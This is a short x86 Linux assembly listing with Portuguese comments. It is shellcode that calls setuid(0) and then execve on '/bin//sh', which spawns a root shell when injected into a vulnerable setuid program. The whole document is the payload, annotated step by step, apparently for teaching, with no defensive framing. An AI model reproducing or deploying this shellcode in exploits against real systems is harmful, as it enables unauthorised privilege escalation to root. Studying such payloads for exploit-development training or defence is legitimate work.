xor     eax, eax        ; zera eax
xor     ebx, ebx        ; ebx = 0 (argumento uid=0 para setuid)
mov     al, 23          ; syscall 23 = setuid
int     0x80            ; chama setuid(0) — eleva o uid para root

push    eax             ; empurra NULL (terminador de string); eax=0 após setuid bem-sucedido
push    0x68732f2f      ; empurra "//sh" (little endian)
push    0x6e69622f      ; empurra "/bin". String "/bin//sh" completa na pilha
mov     ebx, esp        ; ebx aponta para "/bin//sh"
push    eax             ; empurra NULL para envp
mov     edx, esp        ; edx aponta para o NULL
push    ebx             ; empurra endereço de "/bin//sh"
mov     ecx, esp        ; ecx aponta para argv[]
mov     al, 11          ; syscall 11 = execve
int     0x80            ; execve("/bin//sh", [...], NULL)
